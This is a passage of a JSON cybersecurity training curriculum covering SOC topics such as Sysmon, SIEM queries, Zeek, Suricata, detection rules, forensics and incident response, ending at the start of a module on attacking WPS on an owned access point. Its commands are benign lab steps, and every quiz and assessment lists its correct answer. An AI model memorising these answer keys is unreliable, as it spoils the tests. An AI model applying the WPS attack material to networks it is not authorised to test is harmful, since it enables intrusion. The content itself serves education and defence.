          "title": "Sysmon process ancestry, network and file telemetry",
          "theory": "Sysmon writes endpoint telemetry. Depending on version/config, it records process creation, network connections, file/registry and DNS events. It observes activity but doesn't classify it.",
          "deepDive": "Process events include image/command/parent/user; network events include destination; file events support timelines. Confirm event schema/config and correlate ancestry, account, hash and connection.",
          "workflow": "Install/configure Sysmon only in private VM, generate benign PowerShell and local connection, query process event and build tree.",
          "commands": [
            {
              "command": "Get-WinEvent -FilterHashtable @{LogName='Microsoft-Windows-Sysmon/Operational'; Id=1; StartTime=(Get-Date).AddHours(-1)} -MaxEvents 20",
              "environment": "Windows SOC lab PowerShell",
              "purpose": "Query recent Sysmon process creation.",
              "options": [
                "LogName Sysmon channel",
                "Id 1 commonly process creation",
                "StartTime lower boundary",
                "MaxEvents bounds"
              ],
              "expected": "Depends on config/activity.",
              "boundary": "Do not install kernel service on daily workstation as first practice."
            }
          ],
          "practice": "Record parent/child/user/image/command/hash/time/destination and alternative explanation.",
          "defender": "Pentest actions should be visible in process/network logs; correlate with test window.",
          "quiz": {
            "question": "What does Sysmon provide?",
            "choices": [
              "Automatic blocking",
              "Detailed endpoint events for downstream analysis",
              "Replaces Event Viewer",
              "Disk encryption"
            ],
            "correct": 1,
            "explanation": "Sysmon supplies telemetry; analyst/SIEM interprets."
          }
        }
      ],
      "assessment": {
        "question": "What should a process investigation include?",
        "choices": [
          "Name only",
          "Parent/child, command, user, path, hash, time and correlated activity",
          "CPU only",
          "Screenshot"
        ],
        "correct": 1,
        "explanation": "Process analysis needs identity and behaviour context."
      },
      "deliverable": "Windows query pack and process-tree investigation."
    },
    {
      "id": "siem-investigations",
      "path": "soc",
      "title": "SIEM fundamentals and investigations with Wazuh, Elastic and Splunk",
      "level": "Easy → Medium",
      "duration": "8–12 h",
      "summary": "Understand data collection, parsing, normalization, indexing, detection, search and source health.",
      "prerequisites": [
        "soc-operations",
        "soc-linux-telemetry",
        "soc-windows-telemetry"
      ],
      "tools": [
        "Wazuh",
        "Elastic",
        "Splunk",
        "KQL",
        "SPL"
      ],
      "sections": [
        {
          "id": "siem-data-pipeline",
          "title": "Agents, collectors, parsers and data quality",
          "theory": "SIEM collects endpoint, identity, network, cloud and app events. Agents gather records; parsers normalize; indexers store/search; detections correlate; cases support work. Timestamps, host identity, dropped events and retention affect detection.",
          "deepDive": "Track agent health, ingestion delay, dropped events and parse errors. Fields like host/user/process/source/destination/event ID/action aren't universal. Missing fields may be schema issues rather than no event.",
          "workflow": "Map Linux and Windows sources through pipeline, inspect raw events, verify host/time/mapping and retention.",
          "commands": [
            {
              "command": "nproc; free -h; df -h /",
              "environment": "Dedicated SOC host/VM",
              "purpose": "Check resources before optional SIEM deploy.",
              "options": [
                "nproc CPU count",
                "free -h memory",
                "df -h disk"
              ],
              "expected": "Host resource info.",
              "boundary": "Don't install multi-service SIEM on low-resource host without planning."
            }
          ],
          "practice": "Draw endpoint→agent→parser→index→detection→case with ownership/retention. Record data gap.",
          "defender": "Pentest telemetry is known activity; check ingestion before declaring detection failure.",
          "quiz": {
            "question": "What makes events useful for detection?",
            "choices": [
              "Every record is alert",
              "Parsing/normalization makes fields reliable and searchable",
              "Events deleted",
              "All sources identical"
            ],
            "correct": 1,
            "explanation": "Detection relies on source health and field meaning."
          }
        },
        {
          "id": "siem-search-zero-results",
          "title": "Search, correlation and zero-result interpretation",
          "theory": "SIEM query languages filter/aggregate stored fields. Investigations correlate failures then success, unusual process ancestry, DNS anomalies, service creation and sensitive access. Build from actual data mapping.",
          "deepDive": "Zero results could mean no event, wrong index/time/field, retention or failed forwarder. Inspect raw docs and source health before negative conclusion. KQL and SPL differ by platform.",
          "workflow": "Inspect raw auth record, filter by host/time, group by account/source, validate against raw records/benign controls.",
          "commands": [
            {
              "command": "jq -c 'select(.result == \"failed\")' labs/professional-evidence/IR-2026-014/logs/application.jsonl | head -n 10",
              "environment": "Kali SOC workspace",
              "purpose": "Filter training JSONL for failed results and show a bounded sample.",
              "options": [
                "jq -c compact one-record output",
                "select filters result field",
                "head -n 10 bounds"
              ],
              "expected": "Matching records depend on fixture.",
              "boundary": "Training case uses synthetic identities/events."
            }
          ],
          "practice": "Write query for failed auth followed by success. Include host/source/time/false positives/missing sources.",
          "defender": "Give pentest source/time for correlation, don't whitelist all activity.",
          "quiz": {
            "question": "A SIEM query returns no records. Check?",
            "choices": [
              "Conclude nothing",
              "Time/index/mapping/source health/raw events",
              "Disable source",
              "Delete query"
            ],
            "correct": 1,
            "explanation": "Empty results can mean query/telemetry issue."
          }
        }
      ],
      "assessment": {
        "question": "What does query with zero hits prove?",
        "choices": [
          "No attack",
          "No matching indexed record for this query",
          "Logs healthy",
          "Endpoint clean"
        ],
        "correct": 1,
        "explanation": "Check source/schema/time before concluding."
      },
      "deliverable": "SIEM data-flow map and tested query."
    },
    {
      "id": "network-analysis-zeek",
      "path": "soc",
      "title": "Network traffic analysis with Wireshark, TShark and Zeek",
      "level": "Medium",
      "duration": "8–12 h",
      "summary": "Analyze PCAP, TCP, DNS/HTTP/TLS and Zeek logs; understand capture/encryption limits.",
      "prerequisites": [
        "networking-foundations",
        "traffic-assessment"
      ],
      "tools": [
        "Wireshark",
        "TShark",
        "tcpdump",
        "Zeek",
        "jq"
      ],
      "sections": [
        {
          "id": "pcap-analysis",
          "title": "PCAP acquisition, packet structure and decoding",
          "theory": "A PCAP records traffic visible at one capture point. Topology, loss, filters, offload, permission and encryption limit visibility. Record interface/filter/timezone/tool/hash and avoid claiming complete network coverage.",
          "deepDive": "Ethernet/IP/TCP/UDP/application dissectors show layers. tcpdump/TShark -r read files; Wireshark display filters only affect shown packets.",
          "workflow": "Use training or own lab PCAP; inspect endpoints/protocol/TCP state and protocol hierarchy.",
          "commands": [
            {
              "command": "tshark -r labs/professional-evidence/IR-2026-014/network/IR-2026-014.pcap -q -z io,phs",
              "environment": "Kali SOC workspace",
              "purpose": "Read training PCAP and print protocol hierarchy.",
              "options": [
                "-r saved capture",
                "-q suppress per-packet",
                "-z io,phs hierarchy stats"
              ],
              "expected": "Protocol hierarchy from supplied capture.",
              "boundary": "Prepared training capture, not live home network."
            }
          ],
          "practice": "Capture worksheet with source/point/filter/time/hash/loss/endpoints/protocols/unknowns.",
          "defender": "Correlate Nmap/ffuf actions with network visibility and rate.",
          "quiz": {
            "question": "What does PCAP represent?",
            "choices": [
              "Every org packet",
              "Traffic visible at one capture point, subject to loss/encryption",
              "Filesystem events",
              "User identity"
            ],
            "correct": 1,
            "explanation": "Visibility is bounded."
          }
        },
        {
          "id": "zeek-logs",
          "title": "Zeek conn.log, dns.log, http.log and TLS logs",
          "theory": "Zeek transforms packet data into structured logs: conn.log, dns.log, http.log, ssl.log and others. conn summarizes connections; DNS/HTTP/TLS logs show protocol metadata where visible.",
          "deepDive": "conn.log can include origin/responder, ports, protocol, service, duration, bytes and connection state. Encrypted HTTPS limits HTTP body visibility. Missing protocol log doesn't prove no request.",
          "workflow": "Run Zeek offline on saved PCAP, inspect conn/dns/http logs and correlate one timestamp with app log.",
          "commands": [
            {
              "command": "zeek -r labs/professional-evidence/IR-2026-014/network/IR-2026-014.pcap",
              "environment": "Kali SOC workspace",
              "purpose": "Run offline Zeek against training PCAP.",
              "options": [
                "-r reads saved PCAP"
              ],
              "expected": "Structured logs for recognized protocols.",
              "boundary": "Training capture only."
            }
          ],
          "practice": "Describe one connection with endpoints/ports/protocol/service/duration/bytes/state and a benign alternative.",
          "defender": "Use Zeek plus endpoint/app logs; explain encryption and visibility limits.",
          "quiz": {
            "question": "Which Zeek log describes connections?",
            "choices": [
              "dns.log",
              "conn.log",
              "files.log",
              "notice.log"
            ],
            "correct": 1,
            "explanation": "conn.log is connection-level metadata."
          }
        }
      ],
      "assessment": {
        "question": "Why preserve PCAP with Zeek logs?",
        "choices": [
          "Duplicates",
          "Raw packets and derived analytics support different evidence layers",
          "Zeek is encrypted",
          "PCAP proves identity"
        ],
        "correct": 1,
        "explanation": "Keep source and derived evidence for review."
      },
      "deliverable": "PCAP hash, Zeek logs and timeline."
    },
    {
      "id": "ids-suricata",
      "path": "soc",
      "title": "Intrusion detection with Suricata and Snort",
      "level": "Medium",
      "duration": "8–12 h",
      "summary": "Run offline IDS analysis, understand signatures/EVE JSON and test rules before inline prevention.",
      "prerequisites": [
        "network-analysis-zeek"
      ],
      "tools": [
        "Suricata",
        "Snort",
        "Zeek",
        "jq"
      ],
      "sections": [
        {
          "id": "ids-ips-suricata",
          "title": "IDS/IPS, Suricata and EVE JSON",
          "theory": "IDS observes/alerts; IPS may block inline and adds operational risk. Suricata supports signatures/protocol inspection. EVE outputs alerts/anomalies/metadata/file/protocol events as JSON.",
          "deepDive": "Start offline. Inspect eve.json/fast.log/SID/revision/classification/flow metadata. Valid config parse doesn't prove rule effectiveness. Empty alerts doesn't prove safe traffic; coverage matters.",
          "workflow": "Analyze owned PCAP into dedicated output folder, inspect JSON event and compare packet evidence.",
          "commands": [
            {
              "command": "mkdir -p ~/cyberquest-soc/suricata && suricata -r labs/professional-evidence/IR-2026-014/network/IR-2026-014.pcap -l ~/cyberquest-soc/suricata",
              "environment": "Kali SOC workspace",
              "purpose": "Run offline Suricata analysis and write logs to folder.",
              "options": [
                "mkdir -p create dir",
                "-r reads PCAP",
                "-l selects output directory"
              ],
              "expected": "Logs including eve.json where enabled.",
              "boundary": "Offline only. Do not enable IPS on daily host."
            }
          ],
          "practice": "Filter EVE alerts, record SID/message/flow and validate packets. Explain why zero alerts is inconclusive.",
          "defender": "Use pentest scan traffic as positive test and benign admin traffic as negative.",
          "quiz": {
            "question": "Main IDS/IPS difference?",
            "choices": [
              "IDS observes/alerts; IPS can block inline",
              "IDS encrypts; IPS decrypts",
              "Windows only",
              "Same"
            ],
            "correct": 0,
            "explanation": "Inline enforcement may disrupt traffic and needs change control."
          }
        },
        {
          "id": "rule-testing",
          "title": "Rule anatomy and false-positive tuning",
          "theory": "Rules describe network behaviour. Useful rules have purpose, source, protocol/flow, stable indicators, severity and owner. Broad rules are noisy; narrow ones miss variation. Measure with positive and benign samples.",
          "deepDive": "Suricata rule fields include action/protocol/addresses/ports/direction/content. Snort config is version-sensitive. Record SID/revision/message and test syntax, positive, negative, false positives.",
          "workflow": "Read installed version, add harmless marker rule, test offline positive/negative cases and document unexpected matches.",
          "commands": [
            {
              "command": "suricata --build-info | head -n 20",
              "environment": "Kali SOC workspace",
              "purpose": "Record Suricata build/features.",
              "options": [
                "--build-info prints build details",
                "head -n 20 limits"
              ],
              "expected": "Version/build details.",
              "boundary": "Read-only; don't overwrite system rule config."
            }
          ],
          "practice": "Detection change record: hypothesis/source/SID/revision/positive/negative/results/owner/rollback.",
          "defender": "Pentester repeats controlled action after detection design to test behaviour rather than fixed string.",
          "quiz": {
            "question": "Why test with benign traffic?",
            "choices": [
              "More alerts",
              "Estimate false positives and validate intended behaviour",
              "Disable IDS",
              "Hide evidence"
            ],
            "correct": 1,
            "explanation": "Detection should distinguish target behaviour from normal."
          }
        }
      ],
      "assessment": {
        "question": "What does syntax test prove?",
        "choices": [
          "Detects all attacks",
          "Config parsed; effectiveness needs positive/negative tests",
          "Network secure",
          "No false positive"
        ],
        "correct": 1,
        "explanation": "Syntax validation isn't detection-quality validation."
      },
      "deliverable": "Offline IDS evidence, rule and test record."
    },
    {
      "id": "threat-hunting",
      "path": "soc",
      "title": "Threat hunting and MITRE ATT&CK",
      "level": "Medium",
      "duration": "7–10 h",
      "summary": "Build hypotheses, search telemetry and map evidence to current ATT&CK defensive content.",
      "prerequisites": [
        "siem-investigations",
        "windows-ad-foundations",
        "network-analysis-zeek"
      ],
      "tools": [
        "MITRE ATT&CK",
        "Elastic",
        "Wazuh",
        "Zeek",
        "KQL",
        "SPL"
      ],
      "sections": [
        {
          "id": "hypothesis-hunting",
          "title": "Hypothesis, source data and hunt results",
          "theory": "Threat hunting searches for behaviour that may not trigger alerts. Start with a testable hypothesis and evidence that can support or weaken it. Hunt is not accusation; good hypothesis can be disproved.",
          "deepDive": "For example multiple auth failures then success from unusual source may indicate credential abuse. Alternatives include user error, VPN, scheduled task and authorized test. Record query/time/source/hits/gaps/alternatives.",
          "workflow": "Define hypothesis, source/fields, bounded time, query and alternatives. Inspect raw events.",
          "commands": [
            {
              "command": "grep -i 'failed password' labs/professional-evidence/IR-2026-014/logs/auth.log | tail -n 20",
              "environment": "Kali SOC workspace",
              "purpose": "Review bounded failed-SSH records from training case.",
              "options": [
                "-i case insensitive",
                "tail -n 20 last twenty"
              ],
              "expected": "Matching lines.",
              "boundary": "Dataset uses synthetic identities/events."
            }
          ],
          "practice": "Hunt report with hypothesis/query/window/sources/hits/gaps/alternatives/confidence/next action.",
          "defender": "Pentest activity supplies controlled test case; don't hardcode single command string.",
          "quiz": {
            "question": "Useful hunt hypothesis?",
            "choices": [
              "Cannot be disproved",
              "Observable behaviour and evidence can support or weaken it",
              "Guarantees incident",
              "Only technique ID"
            ],
            "correct": 1,
            "explanation": "A hypothesis is testable."
          }
        },
        {
          "id": "attack-defensive-model",
          "title": "ATT&CK tactics, techniques and detection strategies",
          "theory": "ATT&CK describes adversary behaviour; it does not prove compromise. Current defensive content uses Detection Strategies and Analytics; older detection descriptions may be outdated.",
          "deepDive": "Map techniques only when observed behaviour supports them. Record platform, strategy, analytic, required data, available logs, query, quality, blind spots and false positives. Mapping doesn't attribute actor/motive.",
          "workflow": "Select observed lab action, locate technique, inspect detection strategy, list telemetry and test positive/benign.",
          "commands": [
            {
              "command": "printf '%s\\n' 'Record behaviour, platform, telemetry and confidence before selecting an ATT&CK technique.'",
              "environment": "SOC analyst workstation",
              "purpose": "Create evidence-first mapping reminder.",
              "options": [],
              "expected": "Reminder prints.",
              "boundary": "Verify against current MITRE site."
            }
          ],
          "practice": "Coverage table: behaviour→technique→source→strategy→analytic/query→gap→validation.",
          "defender": "Purple-team team compares actual behaviour and telemetry; technique ID without evidence isn't useful.",
          "quiz": {
            "question": "What must accompany ATT&CK mapping?",
            "choices": [
              "ID only",
              "Observed behaviour/platform/evidence/detection context",
              "Assumed motive",
              "Screenshot"
            ],
            "correct": 1,
            "explanation": "Mapping must follow evidence."
          }
        }
      ],
      "assessment": {
        "question": "Useful hunt report includes?",
        "choices": [
          "Number of IDs",
          "Question/query/time/evidence/alternatives/gaps",
          "Alert colour",
          "Guess"
        ],
        "correct": 1,
        "explanation": "Another analyst should reproduce and challenge the conclusion."
      },
      "deliverable": "Evidence-backed hunt report and ATT&CK coverage matrix."
    },
    {
      "id": "detection-engineering",
      "path": "soc",
      "title": "Detection engineering with Sigma and YARA",
      "level": "Medium",
      "duration": "10–14 h",
      "summary": "Write/test log detections and file-pattern rules with positive/negative data, field mapping and versioning.",
      "prerequisites": [
        "siem-investigations",
        "threat-hunting",
        "python-security"
      ],
      "tools": [
        "Sigma",
        "YARA",
        "Wazuh",
        "Elastic",
        "Python"
      ],
      "sections": [
        {
          "id": "sigma-detection",
          "title": "Sigma rules and backend conversion",
          "theory": "Sigma is generic YAML format for log detection. It separates detection idea from one SIEM language, but mappings/backend behaviour matter. Rules include metadata/log source/selections/condition/false-positive notes.",
          "deepDive": "Start from observed behaviour and reliable fields. Avoid exact command-only rules when ancestry/account context is better. Validate YAML/schema, convert and test positive/benign events; version rules.",
          "workflow": "Write a rule for lab event, validate, convert if supported and test against benign/positive.",
          "commands": [
            {
              "command": "python3 -c 'import yaml; yaml.safe_load(open(\"rules/lab-detection.yml\", encoding=\"utf-8\")); print(\"YAML parsed\")'",
              "environment": "Kali SOC project venv",
              "purpose": "Parse local detection file for YAML syntax.",
              "options": [
                "safe_load parses YAML",
                "encoding defines text decoding"
              ],
              "expected": "YAML parsed if syntax valid.",
              "boundary": "Syntax success doesn't prove Sigma schema/analytic; use venv."
            }
          ],
          "practice": "Submit YAML/backend query/mapped fields/positive/benign/false-positive notes.",
          "defender": "Repeat controlled pentest action after rule design.",
          "quiz": {
            "question": "What does Sigma provide?",
            "choices": [
              "SIEM database",
              "Generic format for log detection logic",
              "Firewall",
              "Malware sandbox"
            ],
            "correct": 1,
            "explanation": "Supported backends convert Sigma to native query language."
          }
        },
        {
          "id": "yara-file-patterns",
          "title": "YARA rules, scans and match interpretation",
          "theory": "YARA matches patterns in files/memory using strings and conditions. It can identify markers but can false positive. A match is a lead, not malware verdict. Use harmless marker or licensed isolated samples.",
          "deepDive": "Rules contain metadata/strings/condition. Test positive/benign files; record rule version/sample hash/tool. Never execute unknown malware on normal host.",
          "workflow": "Read syntax, create harmless marker/rule, scan positive/negative, document limitation.",
          "commands": [
            {
              "command": "yara --version; yara labs/professional-evidence/IR-2026-014/rules/training-marker.yar labs/professional-evidence/IR-2026-014/host/training-artifact.txt",
              "environment": "Kali SOC workspace",
              "purpose": "Record version and run harmless repository marker rule.",
              "options": [
                "--version installed version",
                "first path rule",
                "second target"
              ],
              "expected": "Rule/file if marker matches.",
              "boundary": "Training marker only, not malware signature."
            }
          ],
          "practice": "Create positive/negative fixtures. Document specificity, false positives, owner and review date.",
          "defender": "Detection owners maintain corpus/version/false-positive process.",
          "quiz": {
            "question": "YARA match proves?",
            "choices": [
              "Host compromised",
              "Input matched rule patterns; context needed",
              "File safe",
              "Antivirus"
            ],
            "correct": 1,
            "explanation": "Pattern match is not an incident verdict."
          }
        }
      ],
      "assessment": {
        "question": "Improve detection quality?",
        "choices": [
          "Positive only",
          "Positive and benign tests, mapping and versioning",
          "Disable logs",
          "One string all attacks"
        ],
        "correct": 1,
        "explanation": "Rules need validation and maintenance."
      },
      "deliverable": "Sigma detection and harmless YARA rule with tests."
    },
    {
      "id": "malware-forensics",
      "path": "soc",
      "title": "Malware triage, digital forensics and evidence integrity",
      "level": "Medium → Hard",
      "duration": "10–16 h",
      "summary": "Preserve evidence, maintain chain of custody, perform static triage and understand safe dynamic-analysis boundaries.",
      "prerequisites": [
        "windows-ad-foundations",
        "network-analysis-zeek",
        "python-security"
      ],
      "tools": [
        "file",
        "sha256sum",
        "strings",
        "YARA",
        "Volatility 3",
        "Autopsy",
        "Sleuth Kit"
      ],
      "sections": [
        {
          "id": "chain-of-custody",
          "title": "Evidence acquisition, hashes and chain of custody",
          "theory": "Forensics starts with preservation. Record who collected evidence, source, time, method, authority and transfers. Hashes detect later byte changes, not origin. Work from verified copies and protect original evidence.",
          "deepDive": "Record evidence ID/source/collector/date-time-timezone/method/tool-version/hash/storage/transfers. Volatile evidence may disappear at shutdown; use approved procedure.",
          "workflow": "Hash training artifact, copy to analysis folder, compare hashes, create evidence register.",
          "commands": [
            {
              "command": "sha256sum labs/professional-evidence/IR-2026-014/host/training-artifact.txt",
              "environment": "Kali SOC workspace",
              "purpose": "Calculate SHA-256 for training artifact.",
              "options": [],
              "expected": "Digest/path.",
              "boundary": "Repository file is training artifact, not live malware/incident."
            }
          ],
          "practice": "Create chain-of-custody CSV; include missing/hash mismatch scenario and response.",
          "defender": "Pentest evidence is sensitive too; minimize collection and redact.",
          "quiz": {
            "question": "Matching SHA-256 hashes establish?",
            "choices": [
              "Benign file",
              "Compared bytes match with high confidence",
              "Author known",
              "Never compromised"
            ],
            "correct": 1,
            "explanation": "Hash equality supports integrity, not provenance."
          }
        },
        {
          "id": "static-file-triage",
          "title": "Static file triage and safe handling",
          "theory": "Static triage inspects file without executing. Begin with type, size, hash, timestamp, signature and strings. Packed binaries and installers can mislead. Unknown samples should not be executed on normal workstation.",
          "deepDive": "file uses signatures/metadata; strings extracts printable content; YARA scans patterns. Dynamic analysis requires VM snapshots/no shared folders/controlled net. Don't visit URLs/commands found in unknown samples.",
          "workflow": "Inspect harmless artifact with file/strings, record metadata and scan benign marker.",
          "commands": [
            {
              "command": "file labs/professional-evidence/IR-2026-014/host/training-artifact.txt; strings -n 8 labs/professional-evidence/IR-2026-014/host/training-artifact.txt",
              "environment": "Kali SOC workspace",
              "purpose": "Identify type and extract strings at least eight characters.",
              "options": [
                "file identifies likely type",
                "strings -n 8 minimum length"
              ],
              "expected": "Fixture type/strings.",
              "boundary": "Only supplied harmless artifact. Do not execute unknown binaries."
            }
          ],
          "practice": "Write static triage report with hash/type/size/time/strings/YARA/tools/limits/confidence.",
          "defender": "Identify pentest artifacts by hash/time so SOC distinguishes approved exercise.",
          "quiz": {
            "question": "Correct statement about static triage?",
            "choices": [
              "Strings prove execution",
              "Indicators support hypotheses but need context",
              "YARA proves attribution",
              "Hashes identify author"
            ],
            "correct": 1,
            "explanation": "Static analysis alone cannot establish execution or attribution."
          }
        }
      ],
      "assessment": {
        "question": "Safest handling of unknown executable?",
        "choices": [
          "Double-click",
          "Hash/inspect statically; isolated VM if dynamic analysis authorized",
          "Upload public",
          "Disable protection"
        ],
        "correct": 1,
        "explanation": "Unknown samples don't belong on everyday workstation."
      },
      "deliverable": "Evidence register, hash manifest and static-triage report."
    },
    {
      "id": "vulnerability-management",
      "path": "soc",
      "title": "Vulnerability and patch management",
      "level": "Easy → Medium",
      "duration": "6–9 h",
      "summary": "Turn asset inventory and scanner output into risk-based remediation, considering backports, exposure, exploitation and verification.",
      "prerequisites": [
        "soc-operations",
        "siem-investigations"
      ],
      "tools": [
        "Nmap",
        "APT",
        "CVSS",
        "NVD",
        "CISA KEV"
      ],
      "sections": [
        {
          "id": "asset-vulnerability-inventory",
          "title": "Asset identity, package provenance and vulnerability evidence",
          "theory": "Management depends on accurate asset ownership/software/build/config/exposure. Scanner findings can be false positives or miss backported fixes. Verify package source, advisory, build and reachable service.",
          "deepDive": "Map findings to owner, criticality, exposure, data sensitivity, preconditions, known exploitation and controls. CVSS is severity; context determines organisational risk. KEV indicates known exploitation, not complete catalogue.",
          "workflow": "Inspect package version in lab, compare distribution advisory and correlate service evidence.",
          "commands": [
            {
              "command": "dpkg-query -W openssh-server; apt-cache policy openssh-server",
              "environment": "Disposable Linux VM",
              "purpose": "Inspect installed OpenSSH state and repository candidate.",
              "options": [
                "dpkg-query -W reports installed package",
                "apt-cache policy shows candidate/origin"
              ],
              "expected": "Version and candidate when installed.",
              "boundary": "Lab VM. Backports mean upstream version alone is insufficient."
            }
          ],
          "practice": "Triage record: owner/build/advisory/exposure/exploitability/CVSS/KEV/controls/due date.",
          "defender": "Pentest supplies validation; defenders confirm inventory and patch status.",
          "quiz": {
            "question": "Upstream version old but distribution backported fix. What next?",
            "choices": [
              "Confirmed vulnerable",
              "Verify distribution release and advisory",
              "Ignore all scans",
              "Destructive exploit"
            ],
            "correct": 1,
            "explanation": "Use distro package/advisory evidence."
          }
        },
        {
          "id": "patch-risk-retest",
          "title": "Risk-based prioritization and patch verification",
          "theory": "Patch priority considers severity, known exploitation, exposure, criticality, mitigation and change risk. Unplanned updates can disrupt critical services. Record owner and rollback plan.",
          "deepDive": "Change plan includes assets/packages, window, backup/snapshot, dependencies, expected impact and verification. After change, inspect installed state, service health, rerun safe check and monitor logs.",
          "workflow": "Snapshot guest, record baseline, apply supported update/fix, check service and retest.",
          "commands": [
            {
              "command": "systemctl is-active ssh; dpkg-query -W openssh-server",
              "environment": "Disposable Linux VM",
              "purpose": "Record SSH service state and package after fix.",
              "options": [
                "systemctl is-active reports state",
                "dpkg-query -W installed version"
              ],
              "expected": "State/version depends on guest.",
              "boundary": "Don't upgrade/restart primary Kali for this exercise."
            }
          ],
          "practice": "Write before/after with owner/snapshot/change/test/service/residual risk/rollback.",
          "defender": "SOC correlates patch events and verifies monitoring resumes.",
          "quiz": {
            "question": "What confirms patch success?",
            "choices": [
              "Ticket closed",
              "Original condition retested, service healthy, monitoring works",
              "Scanner removed",
              "Host powered off"
            ],
            "correct": 1,
            "explanation": "Verify security property, business function and telemetry."
          }
        }
      ],
      "assessment": {
        "question": "Best remediation priority?",
        "choices": [
          "CVSS only",
          "Severity plus exploitation, exposure, business impact and controls",
          "Count only",
          "Report age"
        ],
        "correct": 1,
        "explanation": "Risk combines technical and organizational context."
      },
      "deliverable": "Risk-ranked vulnerability register and verified remediation."
    },
    {
      "id": "incident-response-capstone",
      "path": "soc",
      "title": "Incident Handling, Recovery and SOC Case Closure",
      "level": "Intermediate",
      "duration": "10–16 h",
      "summary": "A complete SOC case from alert validation and scoping to evidence, containment, eradication, recovery, reporting and lessons learned.",
      "prerequisites": [
        "soc-operations",
        "soc-linux-telemetry",
        "soc-windows-telemetry",
        "siem-investigations",
        "network-analysis-zeek",
        "detection-engineering",
        "malware-forensics"
      ],
      "tools": [
        "NIST SP 800-61 Rev. 3",
        "Wazuh",
        "Elastic",
        "Sigma",
        "Zeek",
        "Python"
      ],
      "sections": [
        {
          "id": "containment-recovery",
          "title": "Containment, eradication, recovery and residual risk",
          "theory": "Containment limits impact while preserving evidence. Eradication removes cause such as compromised credentials, persistence or vulnerable config. Recovery restores trusted service and verifies monitoring. Decisions balance risk, service continuity and authority.",
          "deepDive": "Consider session revocation, account disablement, endpoint isolation, egress filter or config change only with approval. Record actor/time/target/outcome. Preserve evidence and verify function before recovery declaration.",
          "workflow": "Use approved local Blue-team range/private endpoint. Triage, identify affected assets, preserve logs/hashes, propose containment and verify after assigned lab change.",
          "commands": [
            {
              "command": "python3 labs/professional-scripts/correlate-incident.py --help",
              "environment": "Kali SOC workspace",
              "purpose": "Read supported options of repository incident-correlation script.",
              "options": [
                "--help displays usage"
              ],
              "expected": "Usage for supported arguments.",
              "boundary": "Training case only unless separate authority exists."
            }
          ],
          "practice": "Submit action log with approval/time/assets/evidence/containment/service impact/recovery check/residual risk.",
          "defender": "Pentester retests issue; SOC verifies detection/response. Share facts without exaggeration.",
          "quiz": {
            "question": "What before declaring recovery complete?",
            "choices": [
              "Alert gone",
              "Service health, controls, monitoring and original test verified",
              "Endpoint reboot",
              "Logs deleted"
            ],
            "correct": 1,
            "explanation": "Recovery needs technical/security/monitoring verification."
          }
        },
        {
          "id": "soc-case-closeout",
          "title": "Complete SOC case: investigate, respond and close",
          "theory": "A complete SOC case connects alert validation, scoping, evidence preservation, containment, eradication, recovery, monitoring validation and stakeholder reporting. Every action needs an owner, approval and recorded outcome.",
          "deepDive": "Use the SOC process to coordinate with system owners and incident leadership. Preserve original logs and hashes, identify the affected identity and assets, record decisions and timestamps, verify the fix and document residual risk. Offensive assessment is a separate role; a SOC analyst may consume its evidence but the SOC path does not become a third career.",
          "workflow": "Validate the alert, establish a timeline, identify affected assets/accounts, preserve evidence, recommend proportionate containment, confirm eradication, verify recovery, monitor for recurrence and write a case report.",
          "commands": [
            {
              "command": "date -Is; hostname; ip -br addr",
              "environment": "Kali native terminal",
              "purpose": "Record source time/host/interfaces before controlled test.",
              "options": [
                "date -Is timestamp offset",
                "hostname host name",
                "ip -br addr interfaces"
              ],
              "expected": "Local host context.",
              "boundary": "Baseline doesn't authorize testing other targets."
            }
          ],
          "practice": "Submit a complete incident case with timeline, scope, evidence hashes, containment decision, recovery checks, residual risk and an executive summary.",
          "defender": "A senior SOC analyst validates that the response reduced risk and restored trusted operations. Retain evidence, record approval and check monitoring after recovery.",
          "quiz": {
            "question": "What closes an incident case defensibly?",
            "choices": [
              "The alert disappears",
              "Evidence-backed recovery verification, monitoring checks and a final report",
              "Deleting logs",
              "Disabling the affected account forever"
            ],
            "correct": 1,
            "explanation": "Case closure requires verified recovery, documented residual risk and stakeholder communication."
          }
        }
      ],
      "assessment": {
        "question": "SOC capstone success?",
        "choices": [
          "Alert generated",
          "Investigation complete, evidence preserved, control improved, fix verified and report delivered",
          "All tools installed",
          "Target vulnerable"
        ],
        "correct": 1,
        "explanation": "Success is a defensible investigation and measurable improvement."
      },
      "deliverable": "Incident report, action log, detection gap and recovery evidence."
    },
    {
      "id": "wifi-wps-attacks",
      "path": "pentest",
      "title": "Attacking Wi-Fi Protected Setup (WPS)",
      "level": "Medium",
      "duration": "5–8 h",
      "summary": "Investigate WPS PIN and push-button enrolment, lockout behaviour, implementation weaknesses and hardening on your personally owned lab access point.",
      "prerequisites": [
        "wireless-assessment"
      ],
      "tools": [
        "wash",
        "Reaver",
        "Bully",
        "Aircrack-ng",
        "Wireshark"
      ],
      "sections": [
        {
          "id": "wps-design",
          "title": "WPS design, PINs and enrolment",
          "theory": "WPS simplifies joining a wireless network. PIN enrolment and push-button configuration (PBC) are different mechanisms. Some PIN implementations expose weaknesses because the verifier design and short PIN space reduce the effective search problem.",
          "deepDive": "Learn registrar/enrollee roles, external and internal registrar, lock state, lockout policy, PBC windows, AP firmware, and the difference between a WPS-capable AP and an AP with WPS currently enabled.",
          "workflow": "On the owner interface, enable WPS temporarily on the spare lab AP, create a test client, inspect WPS advertisements and confirm AP lockout behaviour.",
          "commands": [
            {
              "command": "wash -i wlan1mon",
              "environment": "Kali native terminal · normal user",
              "purpose": "Passively list WPS advertisements visible to the selected adapter.",
              "options": [
                "wash is the WPS discovery utility",
                "-i selects the monitor-mode interface",
                "wlan1mon is an example name; use the interface you created"
              ],
              "expected": "Rows may show BSSID, channel, RSSI, WPS version and lock status; columns vary by release.",
              "boundary": "Keep records only for your lab BSSID; do not interact with other APs."
            },
            {
              "command": "iw dev wlan1mon info",
              "environment": "Kali native terminal · normal user",
              "purpose": "Confirm interface name, type and channel before testing.",
              "options": [
                "iw is the nl80211 wireless utility",
                "dev selects a wireless interface",
                "info displays interface details"
              ],
              "expected": "The output identifies the interface and its type; monitor mode should report type monitor.",
              "boundary": "Read-only. Verify the interface belongs to your own adapter."
            }
          ],
          "practice": "Record WPS enabled/disabled, configured method, AP lock status, firmware and whether lockout is enforced.",
          "defender": "Disable WPS when unnecessary, monitor enrolment requests and lockouts, and review firmware/configuration changes.",
          "quiz": {
            "question": "Does a physical WPS button prove WPS PIN enrolment is enabled?",
            "choices": [
              "Yes",
              "No; the AP may support PBC only or have WPS disabled",
              "Only on WPA3",
              "It proves the PIN is secure"
            ],
            "correct": 1,
